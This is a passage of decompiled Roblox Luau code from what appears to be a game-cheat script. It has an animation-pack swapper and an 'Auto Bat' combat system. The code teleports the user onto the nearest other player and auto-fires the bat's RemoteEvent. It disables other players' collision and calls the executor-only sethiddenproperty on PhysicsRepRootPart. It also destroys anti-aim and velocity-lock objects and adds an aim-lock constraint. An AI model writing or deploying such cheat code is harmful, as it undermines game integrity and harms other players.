"rbxassetid://616013216", jump = "rbxassetid://616008936", fall = "rbxassetid://616005863", climb = "rbxassetid://616003713", swim = "rbxassetid://616006778", swimidle = "rbxassetid://616006778"}, Astronaut = {idle1 = "rbxassetid://891621366", idle2 = "rbxassetid://891621366", walk = "rbxassetid://891636393", run = "rbxassetid://891636393", jump = "rbxassetid://891627522", fall = "rbxassetid://891617961", climb = "rbxassetid://891609353", swim = "rbxassetid://891621366", swimidle = "rbxassetid://891621366"}, Pirate = {idle1 = "rbxassetid://750781874", idle2 = "rbxassetid://750781874", walk = "rbxassetid://750785693", run = "rbxassetid://750783738", jump = "rbxassetid://750782230", fall = "rbxassetid://750780242", climb = "rbxassetid://750779899", swim = "rbxassetid://750781874", swimidle = "rbxassetid://750781874"}, Toy = {idle1 = "rbxassetid://782841498", idle2 = "rbxassetid://782841498", walk = "rbxassetid://782843345", run = "rbxassetid://782842708", jump = "rbxassetid://782847020", fall = "rbxassetid://782846423", climb = "rbxassetid://782843869", swim = "rbxassetid://782841498", swimidle = "rbxassetid://782841498"}, Vampire = {idle1 = "rbxassetid://1083445855", idle2 = "rbxassetid://1083445855", walk = "rbxassetid://1083473930", run = "rbxassetid://1083462077", jump = "rbxassetid://1083455352", fall = "rbxassetid://1083443587", climb = "rbxassetid://1083439238", swim = "rbxassetid://1083445855", swimidle = "rbxassetid://1083445855"}, Werewolf = {idle1 = "rbxassetid://1083195517", idle2 = "rbxassetid://1083195517", walk = "rbxassetid://1083178339", run = "rbxassetid://1083216690", jump = "rbxassetid://1083218792", fall = "rbxassetid://1083189019", climb = "rbxassetid://1083182000", swim = "rbxassetid://1083195517", swimidle = "rbxassetid://1083195517"}, Rthro = {idle1 = "rbxassetid://2510196951", idle2 = "rbxassetid://2510196951", walk = "rbxassetid://2510202577", run = "rbxassetid://2510198475", jump = "rbxassetid://2510197830", fall = "rbxassetid://2510195892", climb = "rbxassetid://2510192778", swim = "rbxassetid://2510196951", swimidle = "rbxassetid://2510196951"}, Stylish = {idle1 = "rbxassetid://616136790", idle2 = "rbxassetid://616136790", walk = "rbxassetid://616146177", run = "rbxassetid://616140816", jump = "rbxassetid://616139451", fall = "rbxassetid://616134815", climb = "rbxassetid://616133594", swim = "rbxassetid://616136790", swimidle = "rbxassetid://616136790"}}
    local v74 = {"Off", "Zombie", "Ninja", "Knight", "Elder", "Levitate", "Astronaut", "Pirate", "Toy", "Vampire", "Werewolf", "Rthro", "Stylish"}
    local v75 = "Off"
    local v76 = nil
    local v77 = nil
    local v78 = function(b1) -- [fn_2_284]
        for w5, w6 in pairs(v73) do
            for w10, w11 in pairs(w6) do
                if not (w11 == b1) then
                    continue
                end
                return true
            end
        end
        return false
    end
    local v79 = function(b1) -- [fn_2_285]
        local w2 = b1:FindFirstChild("Animate")
        if not w2 then
            return
        end
        local w3 = function(c1) -- [fn_2_285_1]
            return (c1 and c1.AnimationId) or nil
        end
        local w4 = {idle1 = w3(w2.idle and w2.idle.Animation1), idle2 = w3(w2.idle and w2.idle.Animation2), walk = w3(w2.walk and w2.walk.WalkAnim), run = w3(w2.run and w2.run.RunAnim), jump = w3(w2.jump and w2.jump.JumpAnim), fall = w3(w2.fall and w2.fall.FallAnim), climb = w3(w2.climb and w2.climb.ClimbAnim), swim = w3(w2.swim and w2.swim.Swim), swimidle = w3(w2.swimidle and w2.swimidle.SwimIdle)}
        if not v78(w4.walk) then
            v76 = w4
        end
    end
    local v80 = function(b1, b2) -- [fn_2_286]
        local w3 = function(c1, c2) -- [fn_2_286_1]
            if c1 and c2 then
                c1.AnimationId = c2
            end
        end
        w3(b1.idle and b1.idle.Animation1, b2.idle1)
        w3(b1.idle and b1.idle.Animation2, b2.idle2)
        w3(b1.walk and b1.walk.WalkAnim, b2.walk)
        w3(b1.run and b1.run.RunAnim, b2.run)
        w3(b1.jump and b1.jump.JumpAnim, b2.jump)
        w3(b1.fall and b1.fall.FallAnim, b2.fall)
        w3(b1.climb and b1.climb.ClimbAnim, b2.climb)
        w3(b1.swim and b1.swim.Swim, b2.swim)
        w3(b1.swimidle and b1.swimidle.SwimIdle, b2.swimidle)
    end
    local v81 = function(b1) -- [fn_2_287]
        v75 = b1
        if v77 then
            v77:Disconnect()
            v77 = nil
        end
        if b1 == "Off" then
            local w2 = v3.Character and v3.Character:FindFirstChild("Animate")
            if v76 and w2 then
                v80(w2, v76)
            end
            return
        end
        local w2 = v73[b1]
        if not w2 then
            return
        end
        v77 = v72.Heartbeat:Connect(function() -- [fn_2_287_1]
            local x1 = v3.Character
            local x2 = x1 and x1:FindFirstChild("Animate")
            if x2 then
                v80(x2, w2)
            end
        end)
    end
    local v82 = function(b1) -- [fn_2_288]
        local w2 = v3.Character
        if w2 then
            v79(w2)
            v81(b1)
            local w3 = w2:FindFirstChildOfClass("Humanoid")
            if w3 then
                for w7, w8 in ipairs(w3:GetPlayingAnimationTracks()) do
                    w8:Stop(0)
                end
                w3:ChangeState(Enum.HumanoidStateType.Running)
            end
        else
            v81(b1)
        end
        v75 = b1
    end
    local v83 = Instance.new("Frame")
    v83.Name = "AnimPackPanel"
    v83.Size = UDim2.new(1, 0, 0, 60)
    v83.BackgroundColor3 = v6
    v83.BorderSizePixel = 0
    v83.LayoutOrder = 90
    v83.Parent = v45
    Instance.new("UICorner", v83).CornerRadius = UDim.new(0, 10)
    local v84 = Instance.new("UIStroke", v83)
    v84.Color = v8
    v84.Thickness = 1.5
    local v85 = Instance.new("TextLabel")
    v85.BackgroundTransparency = 1
    v85.Position = UDim2.new(0, 8, 0, 4)
    v85.Size = UDim2.new(0, 120, 0, 16)
    v85.Text = "ANIMATIONS"
    v85.Font = Enum.Font.GothamBold
    v85.TextSize = 11
    v85.TextColor3 = v12
    v85.TextXAlignment = Enum.TextXAlignment.Left
    v85.Parent = v83
    local v86 = v53(v83, UDim2.new(0, 8, 0, 28), UDim2.new(0, 28, 0, 22), "<", false)
    local v87 = v53(v83, UDim2.new(0, 40, 0, 28), UDim2.new(1, -80, 0, 22), "Off", true)
    local v88 = v53(v83, UDim2.new(1, -36, 0, 28), UDim2.new(0, 28, 0, 22), ">", false)
    local v89 = function(b1) -- [fn_2_289]
        for w5, w6 in ipairs(v74) do
            if not (w6 == b1) then
                continue
            end
            return w5
        end
        return 1
    end
    local v90 = function(b1) -- [fn_2_290]
        if (not v73[b1]) and (b1 ~= "Off") then
            b1 = "Off"
        end
        v87.Text = b1
        if b1 == "Off" then
            v81("Off")
        else
            v82(b1)
        end
        v75 = b1
    end
    v86.MouseButton1Click:Connect(function() -- [fn_2_291]
        local w1 = v89(v75) - 1
        if w1 < 1 then
            w1 = #v74
        end
        v90(v74[w1])
    end)
    v88.MouseButton1Click:Connect(function() -- [fn_2_292]
        local w1 = v89(v75) + 1
        if w1 > (#v74) then
            w1 = 1
        end
        v90(v74[w1])
    end)
    v3.CharacterAdded:Connect(function() -- [fn_2_293]
        if v75 ~= "Off" then
            task.wait(0.6)
            if v75 ~= "Off" then
                v82(v75)
            end
        end
    end)
    v47.animPack = {get = function() -- [fn_2_294]
        return v75
    end, set = function(b1) -- [fn_2_295]
        v90(b1)
    end}
    v45 = v44.MAIN
    v45 = v44.COMBAT
    local v72 = game:GetService("RunService")
    local v73 = game:GetService("Debris")
    local v74, v75 = -540, -420
    local v76, v77 = -75, 200
    local v78 = 100
    local v79 = Color3.fromRGB(0, 120, 240)
    local v80 = {on = false, mode = "V1", colMode = "V1", tpDist = 8, hitCd = false}
    local v81, v82 = nil, nil
    local v83 = {lastSafeCF = nil, markerTarget = nil, markerGroundCF = nil, marker = nil, ragLatched = false, lastPos = nil, lastT = 0, recoverUntil = 0, repRoot = false}
    local v84 = nil
    local v85 = function(b1) -- [fn_2_296]
        return (b1 >= v74) and (b1 <= v75)
    end
    local v86 = function(b1) -- [fn_2_297]
        return (b1 >= v76) and (b1 <= v77)
    end
    local v87, v88 = false, nil
    v89 = function(b1) -- [fn_2_298]
        b1 = b1 == true
        if b1 == v87 then
            return
        end
        v87 = b1
        if v88 then
            v88:Disconnect()
            v88 = nil
        end
        if b1 then
            v88 = v72.Stepped:Connect(function() -- [fn_2_298_1]
                for x4, x5 in ipairs(v1:GetPlayers()) do
                    if not ((x5 ~= v3) and x5.Character) then
                        continue
                    end
                    for x9, x10 in ipairs(x5.Character:GetDescendants()) do
                        if not (x10:IsA("BasePart") and x10.CanCollide) then
                            continue
                        end
                        x10.CanCollide = false
                    end
                end
            end)
        end
    end
    local v90 = function() -- [fn_2_299]
        if not v83.repRoot then
            return
        end
        if (v82 and v82.Parent) and sethiddenproperty then
            pcall(function() -- [fn_2_299_1]
                sethiddenproperty(v82, "PhysicsRepRootPart", v82)
            end)
        end
        v83.repRoot = false
    end
    local v91 = function() -- [fn_2_300]
        if v83.marker then
            pcall(function() -- [fn_2_300_1]
                v83.marker:Destroy()
            end)
            v83.marker = nil
        end
        v84 = nil
    end
    local v92 = function(b1) -- [fn_2_301]
        v83.lastSafeCF = nil
        v83.ragLatched = false
        if not b1 then
            v91()
            v83.markerTarget = nil
            v83.markerGroundCF = nil
        end
        v83.lastPos = nil
        v83.lastT = 0
        v83.recoverUntil = 0
        if (((v82 and v82.Parent) and (v82.Position.Y > (-30))) and v85(v82.Position.X)) and v86(v82.Position.Z) then
            v83.lastSafeCF = v82.CFrame
            v83.lastPos = v82.Position
            v83.lastT = tick()
        end
    end
    local v93 = function() -- [fn_2_302]
        local w1 = v80.on and (v80.mode == "V2")
        local w2 = not w1
        if v80.on and (v80.mode == "Perso") then
            w2 = v80.colMode == "V1"
        end
        if (v80.on and (v80.mode == "V2")) and v83.ragLatched then
            w2 = true
        end
        if not v80.on then
            w2 = false
        end
        v89(w2)
    end
    local v94 = function() -- [fn_2_303]
        local w1 = v3.Character
        if not w1 then
            return nil
        end
        local w2 = w1:FindFirstChild("Bat")
        if w2 then
            return w2
        end
        local w3 = v3:FindFirstChild("Backpack")
        if w3 then
            w2 = w3:FindFirstChild("Bat")
            if w2 then
                w2.Parent = w1
                return w2
            end
        end
        return nil
    end
    local v95 = function() -- [fn_2_304]
        if v80.hitCd then
            return
        end
        v80.hitCd = true
        pcall(function() -- [fn_2_304_1]
            local x1 = v94()
            if x1 then
                x1:Activate()
                local x2 = x1:FindFirstChildWhichIsA("RemoteEvent")
                if x2 then
                    x2:FireServer()
                end
            end
        end)
        task.delay(0.08, function() -- [fn_2_304_2]
            v80.hitCd = false
        end)
    end
    local v96 = function() -- [fn_2_305]
        if not v82 then
            return nil
        end
        local w1, w2 = nil, math.huge
        for w6, w7 in ipairs(v1:GetPlayers()) do
            if not ((w7 ~= v3) and w7.Character) then
                continue
            end
            local w8 = w7.Character:FindFirstChild("HumanoidRootPart")
            local w9 = w8 ~= nil
            if w9 and ((v80.mode == "V2") or (v80.mode == "Perso")) then
                local w10 = w7.Character:FindFirstChildOfClass("Humanoid")
                local w11 = w8.Position
                w9 = (((((w10 ~= nil) and (w10.Health > 0)) and (w11.Y >= (-30))) and (w11.Y <= 75)) and v85(w11.X)) and v86(w11.Z)
            end
            if w9 then
                local w10 = (v82.Position - w8.Position).Magnitude
                if w10 < w2 then
                    w2 = w10
                    w1 = w7
                end
            end
        end
        return w1, w2
    end
    local v97 = function(b1) -- [fn_2_306]
        v91()
        local w2 = Instance.new("Part")
        w2.Name = "AutoBatLastTargetPosition"
        w2.Anchored = true
        w2.CanCollide = false
        w2.CanTouch = false
        w2.CanQuery = false
        w2.CastShadow = false
        w2.Shape = Enum.PartType.Ball
        w2.Size = Vector3.new(2.4, 2.4, 2.4)
        w2.Material = Enum.Material.Neon
        w2.Color = v79
        w2.Transparency = 0.15
        w2.CFrame = b1
        local w3 = Instance.new("BillboardGui")
        w3.AlwaysOnTop = true
        w3.Size = UDim2.new(0, 150, 0, 34)
        w3.StudsOffset = Vector3.new(0, 2.2, 0)
        w3.Parent = w2
        local w4 = Instance.new("TextLabel")
        w4.Size = UDim2.fromScale(1, 1)
        w4.BackgroundTransparency = 1
        w4.Text = "LAST POSITION"
        w4.TextColor3 = Color3.new(1, 1, 1)
        w4.TextStrokeTransparency = 0
        w4.Font = Enum.Font.GothamBold
        w4.TextSize = 13
        w4.Parent = w3
        w2.Parent = workspace
        v83.marker = w2
        v84 = b1.Position + Vector3.new(0, 1.8, 0)
    end
    local v98 = function(b1) -- [fn_2_307]
        if b1 then
            if b1 ~= v83.markerTarget then
                v91()
                v83.markerTarget = b1
                v83.markerGroundCF = nil
            end
            local w2 = b1.Character
            local w3 = w2 and w2:FindFirstChild("HumanoidRootPart")
            local w4 = w2 and w2:FindFirstChildOfClass("Humanoid")
            local w5 = (w3 and w3.AssemblyLinearVelocity) or Vector3.zero
            local w6 = Vector3.new(w5.X, 0, w5.Z).Magnitude
            if (((((((w3 and w4) and (w4.Health > 0)) and ((v80.mode ~= "Perso") or (w6 <= v78))) and (w4.FloorMaterial ~= Enum.Material.Air)) and (w3.Position.Y >= (-30))) and (w3.Position.Y <= 75)) and v85(w3.Position.X)) and v86(w3.Position.Z) then
                local w7 = RaycastParams.new()
                w7.FilterType = Enum.RaycastFilterType.Exclude
                w7.FilterDescendantsInstances = {w2}
                local w8 = workspace:Raycast(w3.Position + Vector3.new(0, 1, 0), Vector3.new(0, -8, 0), w7)
                if w8 then
                    v83.markerGroundCF = CFrame.new(w8.Position + Vector3.new(0, 1.2, 0))
                    v91()
                end
            end
            return
        end
        local w2 = v83.markerTarget
        local w3 = w2 and w2.Character
        local w4 = w3 and w3:FindFirstChild("HumanoidRootPart")
        local w5 = w3 and w3:FindFirstChildOfClass("Humanoid")
        if ((not w4) or (not w5)) or (w5.Health <= 0) then
            v91()
            v83.markerTarget = nil
            v83.markerGroundCF = nil
            return
        end
        local w6 = w4.Position
        local w7 = (((w6.Y < (-30)) or (w6.Y > 75)) or (not v85(w6.X))) or (not v86(w6.Z))
        if (w7 and v83.markerGroundCF) and (not v83.marker) then
            v97(v83.markerGroundCF)
        elseif not w7 then
            v91()
        end
    end
    local v99 = function(b1, b2, b3) -- [fn_2_308]
        if (not b1) or (not b2) then
            return false
        end
        local w4 = tick()
        local w5 = b1.Position
        local w6 = b1.AssemblyLinearVelocity
        local w7 = workspace.FallenPartsDestroyHeight or (-500)
        local w8 = math.max(w7 + 80, -55)
        local w9 = (v83.lastPos and ((w4 - (v83.lastT or w4)) <= 0.3)) and (w5.Y < (v83.lastPos.Y - 55))
        local w10 = (w6.Y < (-140)) or (w6.Magnitude > 700)
        local w11 = w5.Y <= w8
        local w12 = (v83.lastSafeCF ~= nil) and (not v85(w5.X))
        local w13 = (v83.lastSafeCF ~= nil) and (not v86(w5.Z))
        local w14 = w4 < (v83.recoverUntil or 0)
        if (((w11 or w9) or w10) or w12) or w13 then
            local w15 = v83.lastSafeCF
            if (b3 and b3.Parent) and (b3.Position.Y > (w8 + 20)) then
                local w16 = (b3.CFrame * CFrame.new(0, 1.4, 3.8)).Position
                w16 = Vector3.new(math.clamp(w16.X, v74, v75), w16.Y, math.clamp(w16.Z, v76, v77))
                w15 = CFrame.lookAt(w16, b3.Position + Vector3.new(0, 0.8, 0))
            end
            pcall(function() -- [fn_2_308_1]
                b1.AssemblyLinearVelocity = Vector3.zero
                b1.AssemblyAngularVelocity = Vector3.zero
                b2.PlatformStand = false
                b2.Sit = false
                b2.AutoRotate = true
                b2:ChangeState(Enum.HumanoidStateType.GettingUp)
                b2:ChangeState(Enum.HumanoidStateType.Running)
                if w15 then
                    b1.CFrame = w15
                end
            end)
            v83.recoverUntil = w4 + 0.45
            w14 = true
        elseif ((((not w14) and (w5.Y > (w8 + 15))) and (math.abs(w6.Y) < 85)) and v85(w5.X)) and v86(w5.Z) then
            v83.lastSafeCF = b1.CFrame
        end
        if w14 then
            pcall(function() -- [fn_2_308_2]
                b1.AssemblyLinearVelocity = Vector3.zero
                b1.AssemblyAngularVelocity = Vector3.zero
            end)
        end
        v83.lastPos = b1.Position
        v83.lastT = w4
        return w14
    end
    local v100 = function(b1) -- [fn_2_309]
        if (v83.ragLatched or (not b1)) or (not b1.Parent) then
            return
        end
        local w2 = b1.Parent:FindFirstChildOfClass("Humanoid")
        if not w2 then
            return
        end
        local w3 = w2:GetState()
        if ((w3 == Enum.HumanoidStateType.Ragdoll) or (w3 == Enum.HumanoidStateType.Physics)) or (w3 == Enum.HumanoidStateType.FallingDown) then
            v83.ragLatched = true
            v89(true)
        end
    end
    local v101 = function(b1) -- [fn_2_310]
        task.wait(0.1)
        v81 = b1:WaitForChild("Humanoid", 5)
        v82 = b1:WaitForChild("HumanoidRootPart", 5)
        v83.repRoot = false
        v92()
        v93()
    end
    v3.CharacterAdded:Connect(v101)
    v3.CharacterRemoving:Connect(v90)
    if v3.Character then
        task.spawn(v101, v3.Character)
    end
    v72.Heartbeat:Connect(function() -- [fn_2_311]
        if not (((v81 and v82) and v81.Parent) and v82.Parent) then
            return
        end
        local w1 = nil
        if ((v80.mode == "V2") or (v80.mode == "Perso")) or v80.on then
            w1 = v96()
        end
        if (v80.mode == "V2") or (v80.mode == "Perso") then
            v98(w1)
        end
        if not v80.on then
            return
        end
        local w2 = ((w1 and w1.Character) and w1.Character:FindFirstChild("HumanoidRootPart")) or nil
        if (not w2) and (v80.mode == "Perso") then
            v90()
        end
        if v80.mode == "V2" then
            local w3 = w2
            if ((not w3) and v83.markerTarget) and v83.markerTarget.Character then
                w3 = v83.markerTarget.Character:FindFirstChild("HumanoidRootPart")
            end
            v100(w3)
            v93()
            if v99(v82, v81, w2) then
                return
            end
        end
        if w2 then
            if sethiddenproperty then
                local w3 = pcall(function() -- [fn_2_311_1]
                    sethiddenproperty(v82, "PhysicsRepRootPart", w2)
                end)
                if v80.mode == "Perso" then
                    v83.repRoot = w3
                end
            end
            if v80.mode == "V2" then
                local w3 = w2.Position - v82.Position
                if w3.Magnitude > 8 then
                    local w4 = math.min(w3.Magnitude, 18)
                    pcall(function() -- [fn_2_311_2]
                        v82.CFrame = v82.CFrame + (w3.Unit * w4)
                    end)
                end
            else
                local w3 = w2.Position + Vector3.new(0, 0.9, 0)
                local w4 = ((v80.mode == "Perso") and v80.tpDist) or 8
                if (v82.Position - w3).Magnitude > w4 then
                    pcall(function() -- [fn_2_311_3]
                        v82.CFrame = CFrame.new(w3)
                    end)
                end
            end
            pcall(function() -- [fn_2_311_4]
                local x1 = workspace.CurrentCamera
                x1.CFrame = CFrame.new(x1.CFrame.Position, w2.Position)
            end)
            v95()
        elseif v80.mode == "Perso" then
            if v84 and ((v82.Position - v84).Magnitude > v80.tpDist) then
                pcall(function() -- [fn_2_311_5]
                    v82.CFrame = CFrame.new(v84)
                end)
            end
        end
    end)
    local v102 = function() -- [fn_2_312]
    
    end
    local v103 = function(b1) -- [fn_2_313]
        b1 = b1 == true
        if v80.on == b1 then
            return
        end
        if not b1 then
            v90()
        end
        v80.on = b1
        if b1 then
            local w2 = v46.BatV2
            if (w2 and w2.get) and w2.get() then
                pcall(w2.set, false)
            end
        end
        v92(true)
        v93()
    end
    local v104 = function(b1, b2) -- [fn_2_314]
        local w3 = Instance.new("Frame")
        w3.Name = "AutoBatPanel"
        w3.Size = UDim2.new(1, 0, 0, b1)
        w3.BackgroundColor3 = v6
        w3.BorderSizePixel = 0
        w3.LayoutOrder = b2
        w3.Parent = v45
        Instance.new("UICorner", w3).CornerRadius = UDim.new(0, 10)
        local w4 = Instance.new("UIStroke", w3)
        w4.Color = v8
        w4.Thickness = 1.5
        local w5 = Instance.new("TextLabel")
        w5.BackgroundTransparency = 1
        w5.Position = UDim2.new(0, 8, 0, 4)
        w5.Size = UDim2.new(0, 100, 0, 16)
        w5.Text = "AUTO BAT"
        w5.Font = Enum.Font.GothamBold
        w5.TextSize = 11
        w5.TextColor3 = v12
        w5.TextXAlignment = Enum.TextXAlignment.Left
        w5.Parent = w3
        return w3
    end
    local v105, v106 = 98, 176
    local v107 = v104(v105, 6)
    v52(v107, UDim2.new(0, 8, 0, 26), "Auto Bat", UDim2.new(0, 100, 0, 18))
    local v108, v109 = v51(v107, UDim2.new(1, -44, 0, 26), false, function(b1) -- [fn_2_315]
        v103(b1)
    end)
    v102 = v109
    local v110 = function(b1, b2, b3, b4) -- [fn_2_316]
        local w5 = {}
        local w6 = math.floor((((v43.AbsoluteSize.X > 0) and ((((v14 - 38) - v17) - 10) - 16)) or 140) / (#b2)) - 4
        local w7 = function(c1) -- [fn_2_316_1]
            for x5, x6 in ipairs(w5) do
                local x7 = b2[x5] == c1
                x6.BackgroundColor3 = (x7 and v9) or v5
                x6.TextColor3 = (x7 and v10) or v11
                local x8 = x6:FindFirstChildOfClass("UIStroke")
                if not (x8) then
                    continue
                end
                x8.Color = (x7 and v8) or v7
            end
        end
        for w11, w12 in ipairs(b2) do
            local w13 = v53(v107, UDim2.new(0, 8 + ((w11 - 1) * (w6 + 4)), 0, b1), UDim2.new(0, w6, 0, 22), w12, w12 == b3)
            w13.MouseButton1Click:Connect(function() -- [fn_2_316_2]
                w7(w12)
                b4(w12)
            end)
            w5[w11] = w13
        end
        return w7
    end
    local v111 = {}
    local v112 = function() -- [fn_2_317]
        local w1 = v80.mode == "Perso"
        v107.Size = UDim2.new(1, 0, 0, (w1 and v106) or v105)
        for w5, w6 in ipairs(v111) do
            w6.Visible = w1
        end
    end
    v52(v107, UDim2.new(0, 8, 0, 54), "Mode", UDim2.new(0, 60, 0, 14))
    local v113 = v110(56 + 14, {"V1", "V2", "Perso"}, v80.mode, function(b1) -- [fn_2_318]
        if (v80.mode == "Perso") and (b1 ~= "Perso") then
            v90()
        end
        v80.mode = b1
        v92()
        v93()
        v112()
    end)
    local v114 = v52(v107, UDim2.new(0, 8, 0, 100), "Collision Mode", UDim2.new(0, 120, 0, 14))
    v114.Visible = false
    table.insert(v111, v114)
    local v115 = nil
    local v116 = #v107:GetChildren()
    v115 = v110(116, {"V1", "V2"}, v80.colMode, function(b1) -- [fn_2_319]
        v80.colMode = b1
        v93()
    end)
    local v117 = v107:GetChildren()
    local v118
    local v119
    local v120
    local v121
    for v118 = v116 + 1, #v117 do
        v117[v118].Visible = false
        table.insert(v111, v117[v118])
    end
    local v116 = v52(v107, UDim2.new(0, 8, 0, 146), "TP Distance", UDim2.new(0, 100, 0, 18))
    v116.Visible = false
    table.insert(v111, v116)
    local v117 = Instance.new("TextBox")
    v117.Name = "AutoBatDist"
    v117.Size = UDim2.new(0, 46, 0, 22)
    v117.Position = UDim2.new(1, -54, 0, 144)
    v117.BackgroundColor3 = v5
    v117.Text = tostring(v80.tpDist)
    v117.Font = Enum.Font.GothamBold
    v117.TextSize = 12
    v117.TextColor3 = v10
    v117.TextXAlignment = Enum.TextXAlignment.Center
    v117.ClearTextOnFocus = false
    v117.Visible = false
    v117.Parent = v107
    Instance.new("UICorner", v117).CornerRadius = UDim.new(0, 6)
    local v118 = Instance.new("UIStroke", v117)
    v118.Color = v8
    v118.Thickness = 1.5
    table.insert(v111, v117)
    v117:GetPropertyChangedSignal("Text"):Connect(function() -- [fn_2_320]
        local w1 = v117.Text:gsub("[^%d%.]", "")
        if v117.Text ~= w1 then
            v117.Text = w1
        end
    end)
    local v119 = function() -- [fn_2_321]
        local w1 = tonumber(v117.Text)
        if w1 then
            v80.tpDist = math.clamp(math.floor((w1 * 10) + 0.5) / 10, 0, 500)
        end
        v117.Text = tostring(v80.tpDist)
    end
    v117.FocusLost:Connect(v119)
    v47.apply.AutoBatDist = v119
    v112()
    v46.AutoBat = {get = function() -- [fn_2_322]
        return v80.on
    end, set = function(b1) -- [fn_2_323]
        v102(b1 == true)
        v103(b1 == true)
    end}
    v47.autoBatMode = {get = function() -- [fn_2_324]
        return {mode = v80.mode, col = v80.colMode}
    end, set = function(b1) -- [fn_2_325]
        if type(b1) ~= "table" then
            return
        end
        if ((b1.mode == "V1") or (b1.mode == "V2")) or (b1.mode == "Perso") then
            v80.mode = b1.mode
            v113(b1.mode)
        end
        if (b1.col == "V1") or (b1.col == "V2") then
            v80.colMode = b1.col
            v115(b1.col)
        end
        v92()
        v93()
        v112()
    end}
    v45 = v44.MAIN
    v45 = v44.COMBAT
    local v72 = game:GetService("RunService")
    local v73 = v3
    local v74, v75 = "_AdaptBP_AngV", "_AdaptBP_Att"
    local v76 = {"LockBAV", "LockAngVel", "LockBodyAtt", "BatLock", "LockBAVAtt", "AutoBatAtt", "AutoBatAV", "AntiAim", "VelocityLock"}
    local v77 = 22
    local v78 = 0.012
    local v79 = 14
    local v80 = 0.28
    local v81 = 55
    local v82 = 7.5
    local v83 = {"AutoLeft", "AutoRight", "AutoBat", "BatV2", "LockEnemy", "BatAimbot"}
    local v84 = {on = false, speed = 60, mode = "V1", runMode = "V1", equipped = false, target = nil, intended = Vector3.zero, angV = nil, att = nil, prevAutoRotate = nil, lastSwing = 0}
    local v85, v86, v87 = nil, nil, nil
    local v88 = function() -- [fn_2_326]
    
    end
    local v89 = function(b1) -- [fn_2_327]
        if (not b1) or (not b1:IsA("Tool")) then
            return false
        end
        local w2 = b1.Name:lower()
        return (w2:find("bat", 1, true) ~= nil) or (w2:find("slap", 1, true) ~= nil)
    end
    local v90 = function() -- [fn_2_328]
        local w1 = v73.Character
        if not w1 then
            return nil
        end
        for w5, w6 in ipairs(w1:GetChildren()) do
            if not (v89(w6)) then
                continue
            end
            return w6
        end
        local w2 = v73:FindFirstChildOfClass("Backpack")
        if w2 then
            for w6, w7 in ipairs(w2:GetChildren()) do
                if not (v89(w7)) then
                    continue
                end
                return w7
            end
        end
        return nil
    end
    local v91 = function(b1) -- [fn_2_329]
        if not b1 then
            return
        end
        pcall(function() -- [fn_2_329_1]
            for x4, x5 in ipairs(v76) do
                local x6 = b1:FindFirstChild(x5)
                if not (x6) then
                    continue
                end
                x6:Destroy()
            end
            for x4, x5 in ipairs(b1:GetChildren()) do
                if not ((x5.Name ~= v74) and (x5.Name ~= v75)) then
                    continue
                end
                local x6 = x5.Name:lower()
                if (((x6:find("lockb") or x6:find("lockangv")) or x6:find("batlock")) or x6:find("antiaim")) or x6:find("velocitylock") then
                    x5:Destroy()
                end
            end
        end)
    end
    local v92 = function(b1) -- [fn_2_330]
        pcall(function() -- [fn_2_330_1]
            local x1 = b1:FindFirstChild(v74)
            if x1 then
                x1:Destroy()
            end
            local x2 = b1:FindFirstChild(v75)
            if x2 then
                x2:Destroy()
            end
        end)
        local w2 = Instance.new("Attachment")
        w2.Name = v75
        w2.Parent = b1
        local w3 = Instance.new("AngularVelocity")
        w3.Name = v74
        w3.Attachment0 = w2
        w3.RelativeTo = Enum.ActuatorRelativeTo.World
        w3.MaxTorque = math.huge
        w3.AngularVelocity = Vector3.zero
        w3.Parent = b1
        local w4 = v84
        local w5 = "att"
        local w6 = v84
        local w7 = "angV"
        local w8, w9 = w2, w3
        w4[w5] = w8
        w6[w7] = w9
    end
    local v93 = function() -- [fn_2_331]
        pcall(function() -- [fn_2_331_1]
            if v84.angV and v84.angV.Parent then
                v84.angV:Destroy()
            end
        end)
        pcall(function() -- [fn_2_331_2]
            if v84.att and v84.att.Parent then
                v84.att:Destroy()
            end
        end)
        local w1 = v84
        local w2 = "angV"
        local w3 = v84
        local w4 = "att"
        local w5, w6 = nil, nil
        w1[w2] = w5
        w3[w4] = w6
    end
    local v94 = function(b1) -- [fn_2_332]
        local w2, w3 = nil, math.huge
        for w7, w8 in ipairs(v1:GetPlayers()) do
            if not ((w8 ~= v73) and w8.Character) then
                continue
            end
            local w9 = w8.Character:FindFirstChild("HumanoidRootPart")
            local w10 = w8.Character:FindFirstChildOfClass("Humanoid")
            if (w9 and w10) and (w10.Health > 0) then
                local w11 = (w9.Position - b1.Position).Magnitude
                if w11 < w3 then
                    w3 = w11
                    w2 = w9
                end
            end
        end
        return w2, w3
    end
    local v95 = function(b1) -- [fn_2_333]
        if b1.PlatformStand then
            return true
        end
        local w2 = b1:GetState()
        return ((w2 == Enum.HumanoidStateType.Physics) or (w2 == Enum.HumanoidStateType.Ragdoll)) or (w2 == Enum.HumanoidStateType.FallingDown)
    end
    local v96 = function() -- [fn_2_334]
        for w4, w5 in ipairs(v83) do
            local w6 = v46[w5]
            if not ((w6 and w6.get) and w6.get()) then
                continue
            end
            return true
        end
        return false
    end
    local v97, v98 = nil, nil
    v99 = function() -- [fn_2_335]
        if not v84.on then
            return
        end
        if v96() then
            v97()
            v88(false)
            return
        end
        local w1 = v73.Character
        local w2 = w1 and w1:FindFirstChildOfClass("Humanoid")
        local w3 = w1 and w1:FindFirstChild("HumanoidRootPart")
        if ((not w3) or (not w2)) or (w2.Health <= 0) then
            return
        end
        local w4 = v46.DropBR
        if (w4 and w4.get) and w4.get() then
            return
        end
        if v95(w2) then
            if v84.angV then
                v84.angV.AngularVelocity = Vector3.zero
            end
            return
        end
        v91(w3)
        if (not v84.angV) or (not v84.angV.Parent) then
            v92(w3)
        end
        if not v84.equipped then
            v84.equipped = true
            if not w1:FindFirstChildOfClass("Tool") then
                local w5 = v90()
                if w5 then
                    pcall(function() -- [fn_2_335_1]
                        w2:EquipTool(w5)
                    end)
                end
            end
        end
        local w5, w6 = v94(w3)
        if not w5 then
            v84.target = nil
            w2.AutoRotate = true
            if v84.angV then
                v84.angV.AngularVelocity = Vector3.zero
            end
            return
        end
        v84.target = w5
        local w7 = w5.AssemblyLinearVelocity or w5.Velocity
        local w8 = v80 or 0.12
        local w9 = (w5.Position + (w7 * w8)) + (w5.CFrame.LookVector * (((w7.Magnitude < 0.1) and 1.2) or 3.5))
        local w10 = w9 - w3.Position
        local w11 = Vector3.new(w10.X, 0, w10.Z)
        w2.AutoRotate = false
        local w12 = w3.CFrame.UpVector:Cross(Vector3.yAxis) * 20
        if (w10.Magnitude > 0.01) and (w11.Magnitude > 0.01) then
